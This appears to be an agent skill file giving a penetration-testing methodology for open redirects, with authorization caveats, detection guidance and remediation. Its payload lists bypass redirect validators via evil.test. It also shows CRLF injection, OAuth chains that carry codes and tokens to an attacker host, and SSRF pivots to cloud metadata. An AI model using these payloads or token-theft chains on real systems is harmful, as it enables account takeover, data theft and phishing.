---
name: godmode-open-redirect
description: "Open redirect testing for authorized web/API engagements: detect redirect sinks (redirect/return/next/url/callback params, Location headers, meta/JS redirects), bypass URL-validation filters (scheme tricks, @-userinfo, backslashes, protocol-relative //, whitelisted-host substring/prefix/suffix flaws, encoding, CRLF, URL-parser differentials), and escalate — OAuth/OIDC redirect_uri authorization-code/token theft to account takeover, returnTo/next parameter OAuth tampering, SSRF pivots via server-side redirects, and credible phishing in auth flows. Load when a parameter controls a redirect/Location, when auditing an OAuth redirect_uri, or when triaging a suspected open redirect. Companion arsenal.md (filter-bypass + OAuth-chain set) and bypasses.md (parser-differential tree)."
version: "1.2.0"
last_verified: "2026-12-31"
category: web
surface: "Web application / OAuth authorization flows"
severity: medium
difficulty: intermediate
triggers:
  - "open redirect"
  - "open redirection"
  - "url redirect bypass"
  - "redirect_uri"
  - "oauth redirect"
  - "token theft redirect"
  - "unvalidated redirect"
tags:
  - open-redirect
  - web
  - oauth
  - phishing
  - account-takeover
mitre:
  - T1190
  - T1566
cwe:
  - CWE-601
owasp:
  - "A01:2021"
  - "A01:2025"
  - "WSTG-CLNT-04"
capec:
  - CAPEC-194
tools:
  - burp-suite
  - caido
  - ffuf
  - oauthscan
prerequisites:
  - godmode-rules-of-engagement
related:
  - godmode-ssrf
  - godmode-oauth
  - godmode-csrf
  - godmode-cors
authorization: required
sources:
  - title: "PortSwigger Web Security Academy — DOM-based open redirection"
    url: "https://portswigger.net/web-security/dom-based/open-redirection"
    kind: docs
  - title: "OWASP WSTG — Testing for Client-side URL Redirect (WSTG-CLNT-04)"
    url: "https://owasp.org/www-project-web-security-testing-guide/stable/4-Web_Application_Security_Testing/11-Client-side_Testing/04-Testing_for_Client-side_URL_Redirect"
    kind: standard
  - title: "OWASP — Unvalidated Redirects and Forwards Cheat Sheet"
    url: "https://cheatsheetseries.owasp.org/cheatsheets/Unvalidated_Redirects_and_Forwards_Cheat_Sheet.html"
    kind: standard
  - title: "Okta Security — Stealing OAuth tokens with open redirects"
    url: "https://sec.okta.com/articles/2021/02/stealing-oauth-tokens-open-redirects"
    date: "2021-02"
    kind: research
  - title: "CyberArk — How secure is your OAuth? Insights from 100 websites"
    url: "https://www.cyberark.com/resources/threat-research/how-secure-is-your-oauth-insights-from-100-websites"
    kind: research
  - title: "PayloadsAllTheThings — Open Redirect"
    url: "https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/Open%20Redirect"
    kind: research
  - title: "IETF RFC 9700 — Best Current Practice for OAuth 2.0 Security"
    url: "https://www.rfc-editor.org/rfc/rfc9700.html"
    date: "2025-01"
    kind: standard
  - title: "GitHub Advisory GHSA-p9j2-gv94-2wf4 — Next.js open redirect / SSRF (CVE-2026-64645)"
    url: "https://github.com/advisories/GHSA-p9j2-gv94-2wf4"
    date: "2026-07"
    kind: advisory
  - title: "NVD — CVE-2025-67716 (Auth0 nextjs-auth0 returnTo OAuth parameter injection)"
    url: "https://nvd.nist.gov/vuln/detail/CVE-2025-67716"
    date: "2025-12"
    kind: cve
  - title: "GitHub Advisory GHSA-8f24-v5vv-gm5j — next-intl middleware open redirect (CVE-2026-40299)"
    url: "https://github.com/advisories/GHSA-8f24-v5vv-gm5j"
    date: "2026-04"
    kind: advisory
  - title: "GitHub Advisory GHSA-5vvp-h2v6-59j6 — nextjs-auth0 post-login returnTo reconstruction (CVE-2026-107369)"
    url: "https://github.com/auth0/nextjs-auth0/security/advisories/GHSA-5vvp-h2v6-59j6"
    date: "2026-10"
    kind: advisory
---

# Open Redirect — Offensive Testing Methodology

An open redirect lets an attacker choose where the application sends a user. On its own it's usually medium severity (credible phishing: the link really is on `target.example` before it bounces to the attacker). The payoff is in *chaining*: an open redirect on a domain an OAuth provider trusts as a `redirect_uri` turns into authorization-code/token theft and account takeover, and a *server-side* redirect can become an SSRF primitive. Modern apps filter redirect destinations, so the craft is in bypassing the validator.

> **Authorization:** Open-redirect and especially OAuth-token-theft PoCs can capture real credentials/tokens if misdirected. Test only within written scope, use test accounts and attacker infrastructure you own, and treat any captured token as sensitive evidence — don't use it beyond proving impact. Phishing simulations require explicit authorization. See `godmode-rules-of-engagement`.

## Quick Workflow

1. **Find redirect sinks:** parameters like `redirect`, `redirect_uri`, `return`, `returnUrl`, `next`, `url`, `dest`, `continue`, `callback`, `r`, `u`; plus `Location` headers, `<meta http-equiv=refresh>`, and JS `location.href = param`.
2. **Confirm** an off-site redirect with a benign external host you control.
3. **If filtered, bypass** the validator (scheme, userinfo `@`, backslashes, protocol-relative `//`, whitelist substring/prefix/suffix flaws, encoding, path tricks).
4. **Classify the redirect:** client-side (DOM/JS/meta) vs server-side (3xx `Location`). Server-side may enable SSRF.
5. **Escalate:** is this sink an OAuth `redirect_uri` or reachable in an auth flow? → attempt code/token theft. Is it a server-side fetch? → SSRF pivot.
6. **Prove impact** with a safe redirect to your own host (or a captured test token), then report with remediation.

---

## Reconnaissance & Surface Mapping

```bash
# Find redirect-ish parameters across crawled URLs (names that commonly control redirects):
cat urls.txt | grep -aiE '([?&])(redirect|redirect_uri|redir|return|returnurl|returnto|next|url|dest|destination|continue|callback|forward|go|out|link|r|u)=' 

# Fuzz a known endpoint for redirect params with an external canary host you control:
ffuf -u 'https://target.example/login?FUZZ=https://canary.your-lab.test' \
     -w redirect-params.txt -mr 'canary.your-lab.test'   # match reflected/redirected canary
```

Also inspect:

```text
- the login / logout / SSO entry points (most redirects live here)
- OAuth authorize URLs:  /authorize?client_id=..&redirect_uri=..&response_type=code|token&scope=..&state=..
- email-verification / password-reset "continue" links
- response Location headers AND client-side sinks (grep JS for location.href/assign/replace, window.open)
```

---

## Detection & Triage

```text
Set param = https://canary.your-lab.test  and observe:
├─ Browser lands on canary (302 Location: https://canary... OR JS location change) -> OPEN REDIRECT
├─ Reflected but not navigated (printed in page) -> maybe XSS, not redirect; re-triage
├─ Rejected / redirected to a safe default -> validator present; go to bypasses
└─ Redirect only to same-host paths -> path-relative only; try the //host and \ tricks below

Classify:
- Server-side (HTTP 3xx with Location:) -> candidate for SSRF if the server itself follows it
- Client-side (DOM/JS/meta refresh)     -> pure browser redirect; good for OAuth/phishing chains
```

Decision: a same-site *client-side* redirect that you can point off-site is exactly the gadget that also bypasses `SameSite=Strict` cookies (see `godmode-csrf`) and that defeats OAuth `redirect_uri` path-only allowlists (below).

---

## Exploitation

### Filter-bypass arsenal

Try these against a validator, from least to most exotic. The `//` and `\` and `@` tricks defeat the most common naive checks.

```text
# Protocol-relative (browser treats //host as absolute; passes "must start with /" checks)
//evil.test
/\/evil.test            (slash-backslash; many parsers normalise \ to /)
/%2f%2fevil.test        (encoded //)
\/\/evil.test

# Userinfo abuse (host is evil.test; everything before @ is "username")
https://target.example@evil.test
https://evil.test\@target.example
https://evil.test%2f@target.example

# Whitelist substring / prefix / suffix flaws
https://target.example.evil.test        (prefix startsWith("https://target.example"), or contains)
https://evil.test/target.example         (contains, in path)
https://eviltarget.example               (suffix endsWith("target.example") with no leading dot: register it)
https://target.example%252f@evil.test    (double-encoded separator)

# Scheme tricks
https:evil.test          (no //)
javascript:alert(1)      (if sink is location.href -> this is XSS; see godmode-xss)
data:text/html,...        (some sinks)

# Backslash / whitespace / control-char host confusion
https://evil.test%09target.example
https://evil.test%00.target.example
https://evil.test#.target.example
https://evil.test?.target.example

# CRLF (if it reaches a Location header) -> header injection / response splitting
%0d%0aLocation:%20https://evil.test
```

Decision tree for whitelist bypass:
- Blocks unless the string **contains** `target.example` → use `https://target.example.evil.test` (own `evil.test`) or `https://evil.test/target.example`.
- Requires **startsWith `/`** → `//evil.test` or `/\evil.test`.
- Requires **startsWith `https://target.example`** (prefix) → `https://target.example@evil.test` (userinfo) or `https://target.example.evil.test`.
- Requires **endsWith `target.example`** (suffix, no leading dot) → register a look-alike such as `https://eviltarget.example`. With a leading dot (`endsWith(".target.example")`) you need a real subdomain (takeover, or a second redirect on it).
- Parses with a lenient URL library → mix `\`, encoded slashes, and `@`; different parsers (validator vs browser) disagree, and the disagreement is the bug.

### DOM-based open redirect

```javascript
// Vulnerable sink pattern:
location.href = new URLSearchParams(location.search).get('returnUrl');
// or location = url;  window.location.replace(url);  document.location = url;
// Payload: ?returnUrl=//evil.test  or  ?returnUrl=https://target.example@evil.test
```

If the sink is `location`/`location.href`/`location.assign`, a `javascript:` URL may execute script → that's DOM XSS, strictly higher impact; pivot to `godmode-xss`.

### OAuth / OIDC redirect_uri → code/token theft → account takeover

This is the high-impact escalation. The authorization server sends the `code` (auth-code flow) or `access_token` (implicit flow, in the URL fragment) to the `redirect_uri`. If you can steer that to an attacker-controlled destination, you capture the victim's credential.

```text
# Case A: redirect_uri validation is loose (allows an open redirect on a trusted host)
#   Legit redirect_uri must be under https://target.example, but target.example has an open redirect:
/authorize?client_id=APP&response_type=code
          &redirect_uri=https://target.example/callback?next=//evil.test
          &scope=openid%20email&state=xyz
#   target.example receives the code, then its OWN open redirect forwards the victim (and the code,
#   if carried in the URL) to evil.test. Attacker exchanges the code -> victim's account.

# Case B: implicit flow, token in fragment, chained to an open redirect that preserves the fragment
/authorize?client_id=APP&response_type=token&redirect_uri=https://target.example/cb&state=xyz
#   if /cb does location=param and the #access_token=... fragment is carried along by the browser,
#   the token ends up on the attacker host.

# Case C: weak redirect_uri matching at the AS itself
redirect_uri=https://target.example.evil.test/cb      (prefix/contains match)
redirect_uri=https://eviltarget.example/cb             (suffix match without a leading dot)
redirect_uri=https://target.example/cb/../../evil      (path-traversal normalised wrong)
redirect_uri=https://target.example@evil.test/cb       (userinfo)
```

Capture flow (lab/your own accounts): host a page on `evil.test` that logs the incoming `code`/`access_token` (query or fragment) and, to prove impact, exchange a *test* code at the token endpoint. CyberArk's study of 100 sites found many accept arbitrary paths appended to a trusted `redirect_uri` — exactly the Case A gadget. See `godmode-oauth` for the full OAuth attack surface (PKCE, state, response_mode).

Key nuance (from the token-theft debate): a stolen `access_token` alone may or may not equal full takeover depending on whether the app also needs a session cookie — report the concrete, demonstrated impact, and note PKCE/exact-matching as the fix.

### SSRF pivot via server-side redirect

If the redirect is followed **server-side** (the app fetches the URL, or an internal client follows the `Location`), an open redirect can bounce an allowlisted outbound request to an internal target — a classic filter-bypass for SSRF:

```text
# App only allows fetching https://target.example/* but follows redirects:
https://target.example/redirect?url=http://169.254.169.254/latest/meta-data/   (cloud metadata)
https://target.example/redirect?url=http://127.0.0.1:6379/                      (internal service)
```

Hand off to `godmode-ssrf` for the internal exploitation; the open redirect is the entry.

### Phishing in auth flows (authorized simulations only)

A link whose visible host is the real `target.example` but which bounces to an attacker page is high-credibility phishing — especially mid-login, where a cloned login page harvests credentials. Only for engagements with explicit phishing authorization.

---

## Payload Arsenal

The filter-bypass block above covers the common path. The **full arsenal** — every parser-differential payload class (userinfo, backslash, protocol-relative, encoding layers, host-confusion control chars, IDN/ideographic dots, CRLF), per-sink variants (`Location` header vs JS `location` vs meta-refresh), and the complete OAuth/OIDC `redirect_uri` + `returnTo`/`next` token-theft chains — is in [`arsenal.md`](arsenal.md).

```text
# Confirm off-site (canary = your host):  ?next=https://canary.your-lab.test
# Core bypass set (from least to most exotic):
//evil.test            /\/evil.test          /%2f%2fevil.test        \/\/evil.test
https://target.example@evil.test            https://evil.test%2f@target.example
https://target.example.evil.test            https://evil.test/target.example
https://evil-target.example                 https:evil.test          https:/evil.test
https://evil.test%09.target.example         https://evil.test%00.target.example
https://evil.test#.target.example           https://evil.test?.target.example
https://evil.test%E3%80%82target.example     (ideographic full stop . normalizes to dot)
%0d%0aLocation:%20https://evil.test           (CRLF -> header injection, if it reaches Location)
```

```text
# OAuth/OIDC escalation (test accounts + your collector only):
# A) trusted-host open redirect carries the code off-site:
/authorize?client_id=APP&response_type=code&redirect_uri=https://target.example/cb?next=//evil.test&scope=openid&state=xyz
# B) implicit-flow token in fragment, preserved by a client-side redirect at /cb
/authorize?client_id=APP&response_type=token&redirect_uri=https://target.example/cb&state=xyz
# C) weak redirect_uri matching at the AS:
redirect_uri=https://target.example.evil.test/cb        (prefix/contains)
redirect_uri=https://eviltarget.example/cb               (suffix, no leading dot)
redirect_uri=https://target.example@evil.test/cb        (userinfo)
redirect_uri=https://target.example/cb/../../evil        (path normalization)
# D) returnTo / next OAuth parameter tampering (CVE-2025-67716 class): inject extra OAuth params
#    or an off-site returnTo that the SDK forwards post-login.
```

---

## Current Techniques & Recent CVEs

Keep this table dated and sourced; refresh on every `last_verified` bump.

| Date | Technique | Applies to | Notes / Source |
|---|---|---|---|
| 2021 (still works) | **OAuth code/token theft via chained open redirect** on a trusted `redirect_uri` host | OAuth/OIDC auth-code & implicit flows | Okta Security research |
| ongoing | **Lax `redirect_uri` path matching** — append arbitrary path/params to a trusted prefix | Authorization servers using prefix/path matching | CyberArk "100 websites" (28/100 failed to validate properly) |
| 2025-01 | **RFC 9700 OAuth Security BCP** mandates **exact** redirect_uri string matching + PKCE for all clients; implicit flow deprecated | OAuth 2.0 deployments | IETF RFC 9700 — use as the remediation standard |
| ongoing | **Parser-differential bypasses** (`\`, encoded `//`, userinfo `@`) between validator and browser/URL lib | Hand-rolled redirect validators | PayloadsAllTheThings / OWASP |
| ongoing | **Open redirect → SameSite=Strict CSRF gadget** (client-side redirect counts as same-site) | Sites with client-side redirects | PortSwigger (see `godmode-csrf`) |
| 2026-07 | **CVE-2026-64645** — Next.js: a `rewrites()` or `redirects()` rule that builds its external destination hostname from request-controlled input can be pointed at any hostname, regardless of the rule's hostname suffix. A `redirects()` rule becomes an open redirect; a `rewrites()` rule becomes SSRF with the response served from the app origin | Next.js 12.0.0–15.5.20, 16.0.0–16.2.10 | cvelistV5 record + GHSA-p9j2-gv94-2wf4 (CVSS 4.0 8.3, CWE-601/CWE-918); fixed 15.5.21 / 16.2.11. Look for rules with `:param` in the destination host |
| 2025 | **CVE-2025-67716** — Auth0 `nextjs-auth0` `returnTo` input-validation flaw lets attackers inject unintended OAuth query params into the authorization request | `@auth0/nextjs-auth0` < 4.13.0 | NVD (CWE-184); fixed 4.13.0 |
| 2026-10 | **CVE-2026-107369** — `nextjs-auth0` validates `returnTo` as same-origin, stores it, then reconstructs it after login into a URL the browser reads as absolute or scheme-relative (validate-then-rebuild differential) | `@auth0/nextjs-auth0` < 4.32.0 | cvelistV5; GHSA-5vvp-h2v6-59j6 |
| 2026-04 | **CVE-2026-40299** — next-intl middleware (`localePrefix: 'as-needed'`) builds redirect targets that the WHATWG URL parser resolves to another host (scheme-relative `//`, control characters the parser strips) | `next-intl` < 4.9.1 | cvelistV5; GHSA-8f24-v5vv-gm5j |

Never cite a product open-redirect CVE from memory — confirm against the vendor advisory. The 2025–2026 pattern is concentrated in JS frameworks/SDKs: `returnTo`/`next`/rewrite handling and URL-parser differentials (CR/LF/tab, backslash). Verify version ranges before citing.

---

## Bypass Playbook

The reliable strategy is a **parser differential**: find input the *validator* reads as same-host but the *browser/HTTP client* resolves to your host. The **full tree** — every differential class mapped to the validator logic it defeats, the WHATWG-URL vs legacy-parser edge cases, and per-language URL-library quirks — is in [`bypasses.md`](bypasses.md).

```text
# Layered encoding against normalising filters:
%2f%2fevil.test          %252f%252fevil.test          %5cevil.test (\)
# Host-confusion characters browsers tolerate but validators mis-split:
evil.test%00.target.example   evil.test%09.target.example   evil.test%E3%80%82target (ideographic dot)
# Case / scheme:
HtTpS://evil.test   https:/evil.test   https:evil.test
# Split the whitelisted token so a "contains" check passes but the browser resolves to evil:
https://evil.test/.target.example   https://evil.test#@target.example
# Backslash normalization (browsers treat \ as /; many validators don't):
https:/\evil.test    https:\\evil.test    /\evil.test
# CR/LF/tab in the path (the next-intl CVE class) — validator trims differently than the router:
/redirect?next=/%0a//evil.test   /%09//evil.test
```

Confirm the actual landing page — reflection isn't redirection — and test the exact URL library the target uses (validator and consumer disagreeing is the bug).

---

## Proving Impact (Safe PoC)

- Redirect to a **benign page on your own domain** (`https://poc.your-lab.test/ok`) — enough to prove the sink. No need to point at a real malicious page.
- For OAuth chains, capture the `code`/`access_token` sent to *your* collector using *your own test account*; demonstrate exchange of a **test** code only, and redact token values in the report.
- Capture: the crafted URL (showing the real target host), the resulting navigation to your host (network log / screenshot), and for OAuth, the captured credential arriving at your collector — with timestamps.
- Don't phish real users or deliver the link outside the test; don't reuse captured tokens beyond proving the single exchange.

## Detection / Defender View

- **In logs/telemetry:** `Location` headers or redirect-param values pointing to external hosts; redirect params containing `//`, `\`, `@`, encoded slashes, or a trusted host as a *substring* of a larger host; OAuth `authorize` requests whose `redirect_uri` has extra paths/params or a lookalike host; spikes of auth-flow redirects to one external domain.
- **Signatures/queries:** alert when a redirect destination's host ∉ allowlist; alert on `redirect_uri` values that don't *exactly* match a registered URI; flag `javascript:`/`data:` in redirect params; monitor outbound server-side requests whose final host differs from the requested host (redirect-based SSRF).
- **Hunt:** client-side sinks (`location = param`) without validation; redirect validators using `contains`/`startsWith`/`endsWith`; OAuth clients still using the implicit flow or prefix-matched redirect URIs.

## Remediation

- **Avoid user-controlled redirect targets.** Prefer server-side mapping: accept an opaque id/token that maps to a fixed internal URL, not a raw URL.
- **If a URL must be accepted, allowlist it:** parse with a robust URL library, compare the **host** against an exact allowlist (scheme + host, not substring/prefix/suffix), and reject anything with userinfo (`@`), backslashes, protocol-relative `//`, or non-`http(s)` schemes.
- **OAuth/OIDC:** enforce **exact** `redirect_uri` string matching (per RFC 9700), require **PKCE** for all clients, use and verify `state`, prefer the auth-code flow over implicit, and ensure the trusted redirect host has **no open redirects** of its own.
- **Server-side fetchers:** don't follow redirects to private/internal ranges; re-validate the post-redirect host against the allowlist (closes the SSRF pivot — see `godmode-ssrf`).
- **Defence in depth:** show an interstitial "you are leaving the site" page for off-site redirects; set redirect params to relative paths only.

## Engagement Cheatsheet

```text
# 1. Enumerate redirect params + Location/meta/JS sinks. Canary = your own host.
# 2. Off-site redirect confirmed? -> done (medium). Filtered? -> bypass:
#    //evil.test | /\evil.test | https://target.example@evil.test | target.example.evil.test | encoded //
# 3. Client-side or server-side? server-side -> try SSRF pivot (169.254.169.254 / 127.0.0.1).
# 4. Is it an OAuth redirect_uri or in an auth flow? -> chain to code/token theft (test account).
# 5. Prove with redirect to YOUR host (or captured test token to YOUR collector); report exact-match fix.
```

## Pitfalls & OPSEC

- **Reflection is not redirection** — confirm the browser actually navigates, not just that the value appears in the page.
- **Parser differentials are the whole game** — the validator and the browser must *disagree*; test the real landing host, not what you expect.
- **`javascript:`/`data:` in a JS location sink is XSS, not (just) open redirect** — triage to the higher-impact bug.
- **OAuth token theft severity varies** — a token without a companion session may not be full takeover; demonstrate and report the concrete impact, not the theoretical worst case.
- **Don't harvest real users' tokens/credentials** — use your own test accounts and collector; phishing needs explicit written authorization.
- **Open redirect alone is often triaged low/medium** by programs — lead with the chain (OAuth ATO, SSRF, SameSite-Strict CSRF) to show real impact.

## Key References

- CWE-601 (URL redirection to untrusted site / open redirect); OWASP A01:2021 / A01:2025 Broken Access Control; WSTG-CLNT-04; CAPEC-194; ATT&CK T1190, T1566.
- PortSwigger Web Security Academy — DOM-based open redirection — https://portswigger.net/web-security/dom-based/open-redirection
- OWASP WSTG — Testing for Client-side URL Redirect — https://owasp.org/www-project-web-security-testing-guide/
- OWASP — Unvalidated Redirects and Forwards Cheat Sheet — https://cheatsheetseries.owasp.org/cheatsheets/Unvalidated_Redirects_and_Forwards_Cheat_Sheet.html
- GHSA-p9j2-gv94-2wf4 — Next.js rewrites/redirects destination host (CVE-2026-64645) — https://github.com/advisories/GHSA-p9j2-gv94-2wf4
- GHSA-8f24-v5vv-gm5j — next-intl open redirect (CVE-2026-40299) — https://github.com/advisories/GHSA-8f24-v5vv-gm5j
- GHSA-5vvp-h2v6-59j6 — nextjs-auth0 returnTo reconstruction (CVE-2026-107369) — https://github.com/auth0/nextjs-auth0/security/advisories/GHSA-5vvp-h2v6-59j6
- Okta Security — Stealing OAuth tokens with open redirects — https://sec.okta.com/articles/2021/02/stealing-oauth-tokens-open-redirects
- CyberArk — How secure is your OAuth? Insights from 100 websites — https://www.cyberark.com/resources/threat-research/how-secure-is-your-oauth-insights-from-100-websites
- PayloadsAllTheThings — Open Redirect — https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/Open%20Redirect
- IETF RFC 9700 — OAuth 2.0 Security Best Current Practice (2025) — https://www.rfc-editor.org/rfc/rfc9700.html
